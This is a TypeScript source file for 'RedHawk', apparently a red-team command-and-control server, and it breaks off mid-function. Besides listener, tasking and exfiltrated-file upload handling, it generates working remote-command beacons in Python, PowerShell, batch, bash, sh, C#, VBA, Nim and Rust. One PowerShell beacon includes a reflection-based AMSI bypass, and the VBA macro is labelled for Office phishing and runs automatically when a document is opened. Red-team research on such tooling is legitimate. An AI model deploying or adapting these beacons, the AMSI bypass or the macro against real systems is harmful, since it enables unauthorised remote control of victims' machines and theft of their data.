/**
 * RedHawk — C2 Server (Command & Control)
 *
 * A lightweight HTTP/HTTPS C2 server that:
 *   - Listens for agent callbacks (HTTP POST)
 *   - Registers and tracks agents
 *   - Queues commands for agents
 *   - Collects task results
 *   - Provides a REST API + WebSocket for the UI
 *
 * Agent protocol:
 *   POST /c2/checkin  — agent heartbeat & command fetch
 *   POST /c2/result   — agent posts task output
 *   POST /c2/upload   — agent uploads exfiltrated files
 *   GET  /c2/poll     — agent polls for new tasks (long-poll fallback)
 */

import * as http from 'http';
import * as https from 'https';
import * as fs from 'fs';
import * as path from 'path';
import * as url from 'url';
import { app } from 'electron';
import { EventEmitter } from 'events';
import { createHash, timingSafeEqual } from 'crypto';
import type { ProfileManager } from './profile-manager';

const MAX_BODY_BYTES = 8 * 1024 * 1024;

export interface C2Agent {
  id: string;
  hostname: string;
  username: string;
  os: string;
  ip: string;
  firstSeen: string;
  lastCheckin: string;
  status: 'online' | 'offline' | 'dead';
  tasks: C2Task[];
}

export interface C2Task {
  id: string;
  agentId: string;
  command: string;
  status: 'queued' | 'sent' | 'completed' | 'failed';
  result: string | null;
  createdAt: string;
  completedAt: string | null;
}

export interface C2Config {
  listenHost: string;
  listenPort: number;
  sslCert?: string;
  sslKey?: string;
  useHttps: boolean;
  killDate: string;
  jitter: number;
  userAgent: string;
  profileName: string;
  /** When set, every /c2 and /api route requires this value in X-RedHawk-Token. */
  authToken?: string;
}

const DEFAULT_CONFIG: C2Config = {
  listenHost: '0.0.0.0',
  listenPort: 8080,
  useHttps: false,
  killDate: new Date(Date.now() + 30 * 24 * 60 * 60 * 1000).toISOString(), // 30 days
  jitter: 3,
  userAgent: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
  profileName: 'default',
  authToken: '',
};

function isLoopback(host: string): boolean {
  const h = host.trim().toLowerCase().replace(/^\[|\]$/g, '');
  return h === '127.0.0.1' || h === 'localhost' || h === '::1';
}

/** Hash both sides so the comparison is constant-width and constant-time. */
function tokenMatches(supplied: string, expected: string): boolean {
  const a = createHash('sha256').update(supplied).digest();
  const b = createHash('sha256').update(expected).digest();
  return timingSafeEqual(a, b);
}

/** Same-millisecond uploads must not overwrite each other. */
function uniqueUpload(dir: string, name: string): string {
  let candidate = name;
  let n = 1;
  while (fs.existsSync(path.join(dir, candidate))) {
    candidate = `${n}_${name}`;
    n += 1;
  }
  return candidate;
}

export class C2Server extends EventEmitter {
  private config: C2Config;
  private server: http.Server | https.Server | null = null;
  private agents: Map<string, C2Agent> = new Map();
  private tasks: Map<string, C2Task> = new Map();
  private running = false;
  private pollClients: Map<string, any[]> = new Map(); // agentId -> response queue
  private profileManager: ProfileManager | null = null;
  private resolvedProfile: any = null;

  constructor(config: Partial<C2Config> = {}) {
    super();
    this.config = { ...DEFAULT_CONFIG, ...config };
  }

  setProfileManager(pm: ProfileManager) {
    this.profileManager = pm;
    this.resolveProfile();
  }

  private resolveProfile() {
    if (!this.profileManager) return;
    this.resolvedProfile = this.profileManager.resolve(this.config.profileName, {
      http: {
        jitter: this.config.jitter,
        sleep: this.config.killDate ? 10 : 5,
        userAgent: this.config.userAgent,
      } as any,
    });
  }

  start(): Promise<boolean> {
    return new Promise((resolve) => {
      if (this.running) {
        resolve(true);
        return;
      }

      // Same rule as the Rust listener: a non-loopback bind without a token is
      // an open C2 on the LAN. Refuse it rather than defaulting to open.
      if (!this.config.authToken && !isLoopback(this.config.listenHost)) {
        this.emit('error', 'refusing to bind a non-loopback address without an auth token');
        resolve(false);
        return;
      }

      const handler = this.handleRequest.bind(this);

      if (this.config.useHttps && this.config.sslCert && this.config.sslKey) {
        try {
          const options = {
            cert: fs.readFileSync(this.config.sslCert),
            key: fs.readFileSync(this.config.sslKey),
          };
          this.server = https.createServer(options, handler);
        } catch (err: any) {
          this.emit('error', `SSL setup failed: ${err.message}`);
          resolve(false);
          return;
        }
      } else {
        this.server = http.createServer(handler);
      }

      this.server.listen(this.config.listenPort, this.config.listenHost, () => {
        this.running = true;
        this.emit('started', {
          host: this.config.listenHost,
          port: this.config.listenPort,
          https: this.config.useHttps,
        });
        resolve(true);
      });

      this.server.on('error', (err: Error) => {
        this.running = false;
        this.emit('error', err.message);
        resolve(false);
      });
    });
  }

  stop(): void {
    if (this.server) {
      this.server.close();
      this.server = null;
    }
    this.running = false;
    this.emit('stopped');
  }

  isRunning(): boolean {
    return this.running;
  }

  getConfig(): C2Config {
    return { ...this.config };
  }

  /** Config safe to return over HTTP or to the renderer: never the token. */
  getPublicConfig(): Omit<C2Config, 'authToken'> & { authEnabled: boolean } {
    const { authToken: _authToken, ...rest } = this.config;
    return { ...rest, authEnabled: Boolean(_authToken) };
  }

  updateConfig(updates: Partial<C2Config>): void {
    // Listener identity and auth cannot be changed through the API while it is
    // running, otherwise a caller could disable authentication on the live
    // listener.
    if (this.running) {
      const locked: (keyof C2Config)[] = [
        'authToken',
        'listenHost',
        'listenPort',
        'useHttps',
        'sslCert',
        'sslKey',
      ];
      for (const key of locked) delete updates[key];
    }
    this.config = { ...this.config, ...updates };
  }

  getAgents(): C2Agent[] {
    return Array.from(this.agents.values()).map((a) => ({
      ...a,
      tasks: a.tasks.slice(-10), // Only last 10 tasks for listing
    }));
  }

  getAgent(id: string): C2Agent | undefined {
    return this.agents.get(id);
  }

  getTasks(agentId?: string): C2Task[] {
    if (agentId) {
      return Array.from(this.tasks.values()).filter((t) => t.agentId === agentId);
    }
    return Array.from(this.tasks.values());
  }

  /**
   * Queue a command for a specific agent
   */
  queueCommand(agentId: string, command: string): C2Task | null {
    const agent = this.agents.get(agentId);
    if (!agent) return null;

    const task: C2Task = {
      id: `task_${Date.now()}_${Math.random().toString(36).slice(2, 8)}`,
      agentId,
      command,
      status: 'queued',
      result: null,
      createdAt: new Date().toISOString(),
      completedAt: null,
    };

    this.tasks.set(task.id, task);
    agent.tasks.push(task);

    this.emit('taskQueued', task);
    return task;
  }

  /**
   * Queue a command for ALL online agents
   */
  broadcastCommand(command: string): C2Task[] {
    const tasks: C2Task[] = [];
    for (const [id, agent] of this.agents) {
      if (agent.status === 'online') {
        const task = this.queueCommand(id, command);
        if (task) tasks.push(task);
      }
    }
    return tasks;
  }

  /**
   * Generate agent payload for various target environments
   * @param agentType - target runtime (python, powershell, powershell-amsi, batch, bash, sh, csharp, vba, nim, rust)
   * @param sleepSeconds - base sleep interval in seconds between check-ins (default: 5)
   * @param jitterPercent - random jitter as percentage of sleep (default: 30)
   * @param killDate - ISO date string after which the agent stops (default: never)
   */
  generateAgentPayload(agentType: string, sleepSeconds: number = 5, jitterPercent: number = 30, killDate?: string): string {
    const host = this.config.listenHost === '0.0.0.0' ? '127.0.0.1' : this.config.listenHost;
    const proto = this.config.useHttps ? 'https' : 'http';
    const serverUrl = `${proto}://${host}:${this.config.listenPort}`;
    const sleepMin = Math.max(1, Math.round(sleepSeconds * (1 - jitterPercent / 100)));
    const sleepMax = Math.round(sleepSeconds * (1 + jitterPercent / 100));
    const killDateLine = killDate
      ? `\nif ([DateTime]::UtcNow -gt [DateTime]::Parse('${killDate}')) { exit }`
      : '';
    // Epoch timestamp for Python kill date check
    const killEpoch = killDate ? Math.floor(new Date(killDate).getTime() / 1000) : 0;

    // Profile-based URIs (fallback to default /c2/ paths)
    const checkinUri = this.profileUri('get');
    const resultUri = this.profileUri('post');
    const uploadUri = this.profileUri('upload');

    // Wrap the switch result so we can post-process URIs
    const raw = (() => {
      switch (agentType) {

      // ── Python Beacon (with jitter, kill date, proper task IDs) ──
      default:
      case 'python': return `
import urllib.request, urllib.parse, json, socket, subprocess, sys, time, uuid, random
C2_URL="${serverUrl}";AID=uuid.uuid4().hex[:8];HN=socket.gethostname();U=subprocess.check_output('whoami',shell=True).decode().strip();O=sys.platform
SLEEP_MIN=${sleepMin};SLEEP_MAX=${sleepMax}${killDate ? `;KILL_EPOCH=${killEpoch}` : ''}
while 1:
 try:${killDate ? '\n  if time.time() > KILL_EPOCH: break' : ''}
  d=json.dumps({"id":AID,"hostname":HN,"username":U,"os":O}).encode()
  r=json.loads(urllib.request.urlopen(urllib.request.Request(f"{C2_URL}/c2/checkin",data=d,headers={"Content-Type":"application/json"},method="POST"),timeout=30).read().decode())
  if r.get("task")and r["task"].get("command"):
   try: o=subprocess.check_output(r["task"]["command"],shell=True,stderr=subprocess.STDOUT,timeout=60).decode()
   except Exception as e: o=str(e)
   urllib.request.urlopen(f"{C2_URL}/c2/result",data=json.dumps({"taskId":r["task"]["id"],"agentId":AID,"output":o,"status":"completed"}).encode(),headers={"Content-Type":"application/json"})
  time.sleep(random.uniform(SLEEP_MIN,SLEEP_MAX))
 except: time.sleep(random.uniform(SLEEP_MIN,SLEEP_MAX))
`.trim();

      // ── PowerShell Beacon (with jitter, kill date, proper task IDs) ──
      case 'powershell': return `
# RedHawk C2 Beacon — PowerShell
# Generated for: ${serverUrl}
# Sleep: ${sleepSeconds}s ±${jitterPercent}% (${sleepMin}-${sleepMax}s)
# Kill date: ${killDate || 'none'}
$c="${serverUrl}"
$id=[System.Guid]::NewGuid().ToString().Substring(0,8)
$sleepMin=${sleepMin};$sleepMax=${sleepMax}
while($true){${killDateLine}
  try{
    $b=@{id=$id;hostname=$(hostname);username=$(whoami);os=((Get-CimInstance Win32_OperatingSystem).Caption)}|ConvertTo-Json
    $r=Invoke-RestMethod -Uri "$c/c2/checkin" -Method POST -Body $b -ContentType "application/json" -TimeoutSec 30
    if($r.task -and $r.task.command){
      try{$o=Invoke-Expression $r.task.command 2>&1|Out-String}catch{$o=$_.Exception.Message}
      $null=Invoke-RestMethod -Uri "$c/c2/result" -Method POST -Body (@{taskId=$r.task.id;agentId=$id;output=$o;status="completed"}|ConvertTo-Json) -ContentType "application/json" -TimeoutSec 30
    }
  }catch{}
  $j=[math]::Floor((Get-Random -Minimum 0 -Maximum 1000)/1000*($sleepMax-$sleepMin)+$sleepMin)
  Start-Sleep -Seconds $j
}`.trim();

      // ── PowerShell Beacon (AMSI-bypassed, with jitter) ──
      case 'powershell-amsi': return `
# RedHawk C2 Beacon — PowerShell (AMSI Bypassed)
# Generated for: ${serverUrl}
# Sleep: ${sleepSeconds}s ±${jitterPercent}% (${sleepMin}-${sleepMax}s)
# Kill date: ${killDate || 'none'}
# AMSI bypass via reflection
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
$c="${serverUrl}"
$id=[System.Guid]::NewGuid().ToString().Substring(0,8)
$sleepMin=${sleepMin};$sleepMax=${sleepMax}
while($true){${killDateLine}
  try{
    $b=@{id=$id;hostname=$(hostname);username=$(whoami);os=((Get-CimInstance Win32_OperatingSystem).Caption)}|ConvertTo-Json
    $r=Invoke-RestMethod -Uri "$c/c2/checkin" -Method POST -Body $b -ContentType "application/json" -TimeoutSec 30
    if($r.task -and $r.task.command){
      try{$o=Invoke-Expression $r.task.command 2>&1|Out-String}catch{$o=$_.Exception.Message}
      $null=Invoke-RestMethod -Uri "$c/c2/result" -Method POST -Body (@{taskId=$r.task.id;agentId=$id;output=$o;status="completed"}|ConvertTo-Json) -ContentType "application/json" -TimeoutSec 30
    }
  }catch{}
  $j=[math]::Floor((Get-Random -Minimum 0 -Maximum 1000)/1000*($sleepMax-$sleepMin)+$sleepMin)
  Start-Sleep -Seconds $j
}`.trim();

      // ── Batch (.bat / CMD) ──
      case 'batch': return `@echo off
REM RedHawk C2 Beacon — Batch
REM Generated for: ${serverUrl}
REM Sleep: ${sleepSeconds}s ±${jitterPercent}%
set "C2=${serverUrl}"
set "ID=%RANDOM%%RANDOM%"
set "SLEEP_MIN=${sleepMin}"
set "SLEEP_MAX=${sleepMax}"
:loop
for /f "tokens=*" %%a in ('hostname') do set "HN=%%a"
for /f "tokens=*" %%b in ('whoami') do set "U=%%b"
${killDate ? `REM Kill date: ${killDate}` : ''}
REM Check-in
curl -s -X POST "%C2%/c2/checkin" -H "Content-Type: application/json" -d "{\\"id\\":\\"%ID%\\",\\"hostname\\":\\"%HN%\\",\\"username\\":\\"%U%\\",\\"os\\":\\"Windows\\"}" > %TEMP%\\c2_resp.json 2>nul
if exist %TEMP%\\c2_resp.json (
  findstr /C:"command" %TEMP%\\c2_resp.json >nul && (
    for /f "tokens=*" %%c in ('python -c "import json;d=json.load(open('%TEMP%\\\\c2_resp.json'));t=d.get('task',{});print(t.get('id','0'));print(t.get('command',''))" 2^>nul') do set "TASK_ID=%%c" && goto :got_task
    :got_task
    for /f "tokens=*" %%d in ('python -c "import json;d=json.load(open('%TEMP%\\\\c2_resp.json'));print(d.get('task',{}).get('command',''))" 2^>nul') do set "CMD=%%d"
    if defined CMD (
      for /f "tokens=*" %%o in ('%CMD% 2^>^&1') do set "OUT=%%o"
      curl -s -X POST "%C2%/c2/result" -H "Content-Type: application/json" -d "{\\"taskId\\":\\"%TASK_ID%\\",\\"agentId\\":\\"%ID%\\",\\"output\\":\\"%OUT%\\",\\"status\\":\\"completed\\"}" >nul 2>nul
    )
  )
  del %TEMP%\\c2_resp.json 2>nul
)
REM Jitter sleep
set /a "JITTER=%RANDOM% %% (%SLEEP_MAX% - %SLEEP_MIN% + 1) + %SLEEP_MIN%"
timeout /t %JITTER% /nobreak >nul
goto loop`.trim();

      // ── Bash / Unix Shell ──
      case 'bash': return `#!/bin/bash
# RedHawk C2 Beacon — Bash
# Generated for: ${serverUrl}
# Sleep: ${sleepSeconds}s ±${jitterPercent}%
C2="${serverUrl}"
ID=$(uuidgen 2>/dev/null || echo $RANDOM$$)
HN=$(hostname)
U=$(whoami)
O=$(uname -s)
SLEEP_MIN=${sleepMin}
SLEEP_MAX=${sleepMax}
${killDate ? `KILL_EPOCH=$(date -d '${killDate}' +%s 2>/dev/null || echo 0)` : ''}
while true; do
  ${killDate ? `[ -n "$KILL_EPOCH" ] && [ "$(date +%s)" -gt "$KILL_EPOCH" ] && exit 0` : ''}
  RESP=$(curl -s -X POST "$C2/c2/checkin" -H "Content-Type: application/json" -d "{\\"id\\":\\"$ID\\",\\"hostname\\":\\"$HN\\",\\"username\\":\\"$U\\",\\"os\\":\\"$O\\"}")
  TASK_ID=$(echo "$RESP" | python3 -c "import sys,json;d=json.load(sys.stdin);t=d.get('task',{});print(t.get('id',''))" 2>/dev/null)
  CMD=$(echo "$RESP" | python3 -c "import sys,json;d=json.load(sys.stdin);print(d.get('task',{}).get('command',''))" 2>/dev/null)
  if [ -n "$CMD" ]; then
    OUTPUT=$(eval "$CMD" 2>&1)
    curl -s -X POST "$C2/c2/result" -H "Content-Type: application/json" -d "{\\"taskId\\":\\"$TASK_ID\\",\\"agentId\\":\\"$ID\\",\\"output\\":\\"$OUTPUT\\",\\"status\\":\\"completed\\"}" >/dev/null
  fi
  JITTER=$(( RANDOM % (SLEEP_MAX - SLEEP_MIN + 1) + SLEEP_MIN ))
  sleep $JITTER
done`.trim();

      // ── Sh (BusyBox / embedded) ──
      case 'sh': return `#!/bin/sh
# RedHawk C2 Beacon — SH (BusyBox compatible)
# Generated for: ${serverUrl}
# Sleep: ${sleepSeconds}s ±${jitterPercent}%
C2="${serverUrl}"
ID=$$$(date +%s)
HN=$(hostname)
U=$(whoami)
O=$(uname -o 2>/dev/null || uname -s)
SLEEP_MIN=${sleepMin}
SLEEP_MAX=${sleepMax}
while true; do
  RESP=$(wget -q -O- --post-data="{\\"id\\":\\"$ID\\",\\"hostname\\":\\"$HN\\",\\"username\\":\\"$U\\",\\"os\\":\\"$O\\"}" --header="Content-Type: application/json" "$C2/c2/checkin" 2>/dev/null)
  TASK_ID=$(echo "$RESP" | sed 's/.*"id":"\\([^"]*\\)".*/\\1/')
  CMD=$(echo "$RESP" | sed 's/.*"command":"\\([^"]*\\)".*/\\1/')
  if [ -n "$CMD" ] && [ "$CMD" != "$RESP" ]; then
    OUTPUT=$(eval "$CMD" 2>&1)
    wget -q -O- --post-data="{\\"taskId\\":\\"$TASK_ID\\",\\"agentId\\":\\"$ID\\",\\"output\\":\\"$OUTPUT\\",\\"status\\":\\"completed\\"}" --header="Content-Type: application/json" "$C2/c2/result" >/dev/null 2>&1
  fi
  JITTER=$(awk "BEGIN{srand();print int(rand()*($SLEEP_MAX-$SLEEP_MIN+1))+$SLEEP_MIN}" 2>/dev/null || echo $SLEEP_MIN)
  sleep $JITTER
done`.trim();

      // ── C# (via csc.exe, .NET Framework on Windows) ──
      case 'csharp': return `
// RedHawk C2 Agent — C# (compile with: csc.exe agent.cs)
// Requires .NET Framework (Windows)
using System;
using System.Net;
using System.Diagnostics;
using System.Text;
using System.Threading;
class Agent {
  static void Main() {
    string c2 = "${serverUrl}";
    string id = Guid.NewGuid().ToString().Substring(0,8);
    string hn = Environment.MachineName;
    string un = Environment.UserName;
    using(var wc = new WebClient()) {
      wc.Headers[HttpRequestHeader.ContentType] = "application/json";
      while(true) {
        try {
          string body = $"{{\\"id\\":\\"{id}\\",\\"hostname\\":\\"{hn}\\",\\"username\\":\\"{un}\\",\\"os\\":\\"Windows\\"}}";
          string resp = wc.UploadString($"{c2}/c2/checkin", "POST", body);
          // Quick JSON parse for task command
          int idx = resp.IndexOf("\\"command\\":\\"");
          if(idx > 0) {
            idx += 11;
            int end = resp.IndexOf("\\"", idx);
            string cmd = resp.Substring(idx, end - idx);
            var psi = new ProcessStartInfo("cmd.exe", "/c " + cmd) { RedirectStandardOutput = true, UseShellExecute = false };
            var p = Process.Start(psi);
            string output = p.StandardOutput.ReadToEnd();
            p.WaitForExit();
            string result = $"{{\\"taskId\\":\\"0\\",\\"agentId\\":\\"{id}\\",\\"output\\":\\"{output.Replace("\\"","\\\\\\"")}\\",\\"status\\":\\"completed\\"}}";
            wc.UploadString($"{c2}/c2/result", "POST", result);
          }
        } catch { }
        Thread.Sleep(5000);
      }
    }
  }
}`.trim();

      // ── VBA Macro (for Office phishing) ──
      case 'vba': return `' RedHawk C2 Agent — VBA Macro
' Paste into Office Document -> Developer -> Visual Basic -> ThisDocument
' Auto-open on document enable
Private Declare PtrSafe Function URLDownloadToFile Lib "urlmon" _
  Alias "URLDownloadToFileA" (ByVal pCaller As Long, ByVal szURL As String, _
  ByVal szFileName As String, ByVal dwReserved As Long, ByVal lpfnCB As Long) As Long
Private Declare PtrSafe Function ShellExecute Lib "shell32.dll" _
  Alias "ShellExecuteA" (ByVal hwnd As Long, ByVal lpOperation As String, _
  ByVal lpFile As String, ByVal lpParameters As String, ByVal nShowCmd As Long) As Long

Sub AutoOpen()
  CheckIn
End Sub

Sub CheckIn()
  Dim c2 As String: c2 = "${serverUrl}"
  Dim id As String: id = Left(CreateObject("Scriptlet.TypeLib").Guid, 8)
  Dim http As Object: Set http = CreateObject("MSXML2.XMLHTTP")
  Dim json As String
  Dim cmd As String, output As String
  
  ' Check-in loop (runs while document is open)
  On Error Resume Next
  Do While True
    json = "{""id"":""" & id & """,""hostname"":""" & Environ("COMPUTERNAME") & """,""username"":""" & Environ("USERNAME") & """,""os"":""Windows""}"
    http.Open "POST", c2 & "/c2/checkin", False
    http.setRequestHeader "Content-Type", "application/json"
    http.Send json
    
    If http.Status = 200 Then
      ' Crude command extraction
      Dim resp As String: resp = http.responseText
      Dim startP As Integer: startP = InStr(resp, """command"":""")
      If startP > 0 Then
        startP = startP + 11
        Dim endP As Integer: endP = InStr(startP, resp, """")
        cmd = Mid(resp, startP, endP - startP)
        output = CreateObject("WScript.Shell").Exec(cmd).StdOut.ReadAll
        json = "{""taskId"":""0"",""agentId"":""" & id & """,""output"":""" & Replace(output, """", """""") & """,""status"":""completed""}"
        http.Open "POST", c2 & "/c2/result", False
        http.setRequestHeader "Content-Type", "application/json"
        http.Send json
      End If
    End If
    Sleep 10000 ' 10 seconds
  Loop
End Sub

#If VBA7 Then
  Private Declare PtrSafe Sub Sleep Lib "kernel32" (ByVal dwMilliseconds As Long)
#Else
  Private Declare Sub Sleep Lib "kernel32" (ByVal dwMilliseconds As Long)
#End If`.trim();

      // ── Nim (compiled executable) ──
      case 'nim': return `# RedHawk C2 Agent — Nim
# Compile: nim c -d:ssl agent.nim
import httpclient, json, os, strutils, times, random, uri

let c2 = "${serverUrl}"
let agentId = random(999999).toHex(8)
let hostname = hostOS()
let username = getEnv("USER", "unknown")
let osInfo = hostOS()

proc checkin(): JsonNode =
  let body = %*{"id": agentId, "hostname": hostname, "username": username, "os": osInfo}
  try:
    let client = newHttpClient()
    let resp = client.post(c2 & "/c2/checkin", body=$body)
    result = parseJson(resp.body)
  except: result = %*{}

proc sendResult(taskId, output: string) =
  let body = %*{"taskId": taskId, "agentId": agentId, "output": output, "status": "completed"}
  try:
    let client = newHttpClient()
    discard client.post(c2 & "/c2/result", body=$body)
  except: discard

while true:
  let resp = checkin()
  if resp.hasKey("task") and resp["task"].hasKey("command"):
    let cmd = resp["task"]["command"].getStr()
    let output = execProcess(cmd).strip()
    sendResult(resp["task"]["id"].getStr(), output)
  sleep(5000)`.trim();

      // ── Rust (compiled) ──
      case 'rust': return `// RedHawk C2 Agent — Rust
// Cargo.toml: [dependencies] reqwest = { version = "0.11", features = ["json", "blocking"] } serde_json = "1.0"
// Build: cargo build --release
use std::process::Command;
use std::thread::sleep;
use std::time::Duration;

fn main() {
    let c2 = "${serverUrl}";
    let agent_id = format!("{:08x}", std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().as_nanos());
    let hostname = hostname::get().unwrap().to_string_lossy().to_string();
    let username = whoami::username();
    
    loop {
        let client = reqwest::blocking::Client::new();
        let checkin = serde_json::json!({"id": agent_id, "hostname": hostname, "username": username, "os": std::env::consts::OS});
        
        if let Ok(resp) = client.post(format!("{}/c2/checkin", c2)).json(&checkin).send() {
            if let Ok(data) = resp.json::<serde_json::Value>() {
                if let Some(task) = data.get("task") {
                    if let Some(cmd_str) = task.get("command").and_then(|c| c.as_str()) {
                        let output = if cfg!(target_os = "windows") {
                            Command::new("cmd").args(&["/C", cmd_str]).output()
                        } else {
                            Command::new("sh").args(&["-c", cmd_str]).output()
                        };
                        
                        let result_text = match output {
                            Ok(o) => String::from_utf8_lossy(&o.stdout).to_string(),
                            Err(e) => format!("Error: {}", e),
                        };
                        
                        let task_id = task.get("id").and_then(|v| v.as_str()).unwrap_or("0").to_string();
                        let result = serde_json::json!({"taskId": task_id, "agentId": agent_id, "output": result_text, "status": "completed"});
                        let _ = client.post(format!("{}/c2/result", c2)).json(&result).send();
                    }
                }
            }
        }
        sleep(Duration::from_secs(5));
    }
}`.trim();
    }
    })();
    // Post-process: replace hardcoded URIs with profile-based URIs
    return raw
      .replace(/\/c2\/checkin/g, checkinUri)
      .replace(/\/c2\/result/g, resultUri)
      .replace(/\/c2\/upload/g, uploadUri);
  }

  /**
   * Handle incoming HTTP requests
   */
  /** Get canonical profile URI — falls back to default paths */
  private profileUri(key: 'get' | 'post' | 'upload'): string {
    try {
      return this.resolvedProfile?.http?.[key]?.uri || `/c2/${key === 'get' ? 'checkin' : key === 'post' ? 'result' : 'upload'}`;
    } catch {
      return `/c2/${key === 'get' ? 'checkin' : key === 'post' ? 'result' : 'upload'}`;
    }
  }

  /** Apply profile response headers + status */
  private applyProfileResponse(key: 'get' | 'post' | 'upload', res: http.ServerResponse) {
    try {
      const ep = this.resolvedProfile?.http?.[key];
      if (ep?.response?.headers) {
        for (const h of ep.response.headers) {
          res.setHeader(h.name, h.value);
        }
      }
      // Always set CORS
      res.setHeader('Access-Control-Allow-Origin', '*');
    } catch {
      res.setHeader('Access-Control-Allow-Origin', '*');
    }
  }

  private handleRequest(req: http.IncomingMessage, res: http.ServerResponse) {
    const parsed = url.parse(req.url || '', true);
    const pathname = parsed.pathname || '';
    const isApi = pathname.startsWith('/api/');

    // C2 agent endpoints keep permissive CORS (agents call from anywhere).
    // The management API does not: a wildcard there lets any page the operator
    // visits drive the listener.
    if (!isApi) {
      res.setHeader('Access-Control-Allow-Origin', '*');
      res.setHeader('Access-Control-Allow-Methods', 'GET, POST, OPTIONS, PATCH, DELETE');
      res.setHeader('Access-Control-Allow-Headers', 'Content-Type, X-RedHawk-Token');
    }

    if (req.method === 'OPTIONS') {
      res.writeHead(204);
      res.end();
      return;
    }

    if (this.config.authToken) {
      const supplied = req.headers['x-redhawk-token'];
      if (!supplied || !tokenMatches(Array.isArray(supplied) ? supplied[0] : supplied, this.config.authToken)) {
        res.writeHead(401, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ error: 'unauthorized' }));
        return;
      }
    }

    // Resolve profile on every request (in case config changes)
    this.resolveProfile();

    // Parse body, capped so one request cannot exhaust memory.
    let body = '';
    let bodyBytes = 0;
    let tooLarge = false;
    req.on('data', (chunk) => {
      if (tooLarge) return;
      bodyBytes += chunk.length;
      if (bodyBytes > MAX_BODY_BYTES) {
        tooLarge = true;
        body = '';
        res.writeHead(413, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ error: 'body too large' }));
        req.destroy();
        return;
      }
      body += chunk;
    });
    req.on('end', () => {
      if (tooLarge) return;
      try {
        const checkinUri = this.profileUri('get');
        const resultUri = this.profileUri('post');
        const uploadUri = this.profileUri('upload');

        if (pathname === checkinUri) {
          this.handleCheckin(body, res, req);
        } else if (pathname === resultUri) {
          this.handleResult(body, res);
        } else if (pathname === uploadUri) {
          this.handleUpload(req, body, res);
        } else if (pathname === '/c2/poll') {
          this.handlePoll(parsed.query, res);
        } else if (pathname?.startsWith('/api/')) {
          this.handleApi(pathname, parsed.query, body, req.method || 'GET', res);
        } else {
          res.writeHead(404, { 'Content-Type': 'application/json' });
          res.end(JSON.stringify({ error: 'not found' }));
        }
      } catch (err: any) {
        res.writeHead(500, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ error: err.message }));
      }
    });
  }

  private handleCheckin(body: string, res: http.ServerResponse, req?: http.IncomingMessage) {
    const data = JSON.parse(body);
    const { id, hostname, username, os, ip } = data;

    if (!id) {
      res.writeHead(400);
      res.end(JSON.stringify({ error: 'missing agent id' }));
      return;
    }

    const now = new Date().toISOString();
    let agent = this.agents.get(id);

    if (!agent) {
      agent = {
        id,
        hostname: hostname || 'unknown',
        username: username || 'unknown',
        os: os || 'unknown',
        ip: ip || req?.socket?.remoteAddress || '',
        firstSeen: now,
        lastCheckin: now,
        status: 'online',
        tasks: [],
      };
      this.agents.set(id, agent);
      this.emit('newAgent', agent);
    } else {
      agent.lastCheckin = now;
      agent.status = 'online';
      agent.ip = ip || agent.ip;
      agent.hostname = hostname || agent.hostname;
      agent.username = username || agent.username;
      if (hostname) agent.hostname = hostname;
      this.emit('agentUpdate', agent);
    }

    // Find next queued task
    const nextTask = agent.tasks.find((t) => t.status === 'queued');
    const response: any = { status: 'ok', agentId: id };

    if (nextTask) {
      nextTask.status = 'sent';
      response.task = { id: nextTask.id, command: nextTask.command };
      this.emit('taskSent', nextTask);
    }

    const getEp = this.resolvedProfile?.http?.get;
    const status = getEp?.response?.status || 200;
    res.writeHead(status, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify(response));
  }

  private handleResult(body: string, res: http.ServerResponse) {
    const data = JSON.parse(body);
    const { taskId, agentId, output, status } = data;

    // A result only lands on a task that belongs to the reporting agent and is
    // still awaiting output. Without both checks any client can overwrite
    // another agent's task by id. There is no taskId "0" fallback: both shipped
    // agents send the real id, and the fallback let any client target a victim's
    // newest sent task without knowing it.
    let task = taskId ? this.tasks.get(String(taskId)) : undefined;
    if (task && task.agentId !== agentId) task = undefined;

    if (task && task.status === 'sent') {
      task.status = status === 'failed' ? 'failed' : 'completed';
      task.result = output || '';
      task.completedAt = new Date().toISOString();
      this.emit('taskResult', task);
    }

    this.applyProfileResponse('post', res);
    const postEp = this.resolvedProfile?.http?.post;
    const respStatus = postEp?.response?.status || 200;
    res.writeHead(respStatus, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ status: 'ok' }));
  }

  private handleUpload(req: http.IncomingMessage, body: string, res: http.ServerResponse) {
    const uploadDir = path.join(app.getPath('userData'), 'c2_uploads');
    try {
      const boundary = req.headers['content-type']?.split('boundary=')[1];
      if (boundary) {
        // Multipart bodies are stored verbatim, boundary and headers included;
        // the .multipart extension makes that explicit instead of implying a
        // clean extracted file.
        if (!fs.existsSync(uploadDir)) fs.mkdirSync(uploadDir, { recursive: true });
        const filename = uniqueUpload(uploadDir, `upload_${Date.now()}.multipart`);
        fs.writeFileSync(path.join(uploadDir, filename), body);
        this.emit('fileUploaded', { filename, size: body.length });
      } else {
        // JSON with base64
        const data = JSON.parse(body);
        if (!data.filename || !data.content) {
          res.writeHead(400, { 'Content-Type': 'application/json' });
          res.end(JSON.stringify({ error: 'filename and content required' }));
          return;
        }
        if (!fs.existsSync(uploadDir)) fs.mkdirSync(uploadDir, { recursive: true });
        const safeName = path.basename(String(data.filename)).replace(/[:\\/\0]/g, '_');
        if (!safeName || safeName === '.' || safeName === '..') {
          res.writeHead(400, { 'Content-Type': 'application/json' });
          res.end(JSON.stringify({ error: 'invalid filename' }));
          return;
        }
        const buffer = Buffer.from(data.content, 'base64');
        const savedName = uniqueUpload(uploadDir, `${Date.now()}_${safeName}`);
        fs.writeFileSync(path.join(uploadDir, savedName), buffer);
        this.emit('fileUploaded', { filename: savedName, size: buffer.length });
      }
    } catch (err: any) {
      this.emit('error', `Upload error: ${err.message}`);
      res.writeHead(500, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ error: 'upload failed' }));
      return;
    }

    this.applyProfileResponse('upload', res);
    const uploadEp = this.resolvedProfile?.http?.upload;
    const upStatus = uploadEp?.response?.status || 200;
    res.writeHead(upStatus, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ status: 'ok' }));
  }

  private handlePoll(query: any, res: http.ServerResponse) {
    const agentId = query.id as string;
